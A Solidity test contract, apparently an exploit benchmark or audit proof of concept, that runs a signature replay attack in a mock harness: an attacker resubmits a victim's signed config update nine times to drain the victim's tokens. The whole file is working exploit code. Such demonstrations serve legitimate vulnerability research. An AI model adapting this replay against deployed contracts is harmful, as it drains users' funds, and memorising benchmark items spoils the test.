// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_456_L00_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xBEEF);
    string private constant SERVER = "app.crestal.network";
    string private constant UPDATED_CONFIG = "updatedConfig";

    address private victim;
    bytes32 private requestID;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        // Fund victim before registration so the harness snapshots the starting balance.
        mockToken.mint(victim, 1000e18);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();
        _approveVictim();
        _createAndProve();
        bytes memory sig = _signUpdate();

        _firstUpdate(sig);
        uint256 afterFirst = mockToken.balanceOf(victim);

        _replay(sig, 9);

        assertLt(mockToken.balanceOf(victim), afterFirst, "replay did not charge victim again");
        assertEq(mockToken.balanceOf(victim), 0, "victim was not drained by replays");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _approveVictim() private {
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndProve() private {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "initialConfig",
            workerAddress,
            SERVER,
            address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proofBase64");
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED_CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _firstUpdate(bytes memory sig) private {
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            UPDATED_CONFIG,
            sig
        );
    }

    function _replay(bytes memory sig, uint256 times) private {
        vm.startPrank(ATTACKER);
        for (uint256 i = 0; i < times; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken),
                projectId,
                requestID,
                UPDATED_CONFIG,
                sig
            );
        }
        vm.stopPrank();
    }
}
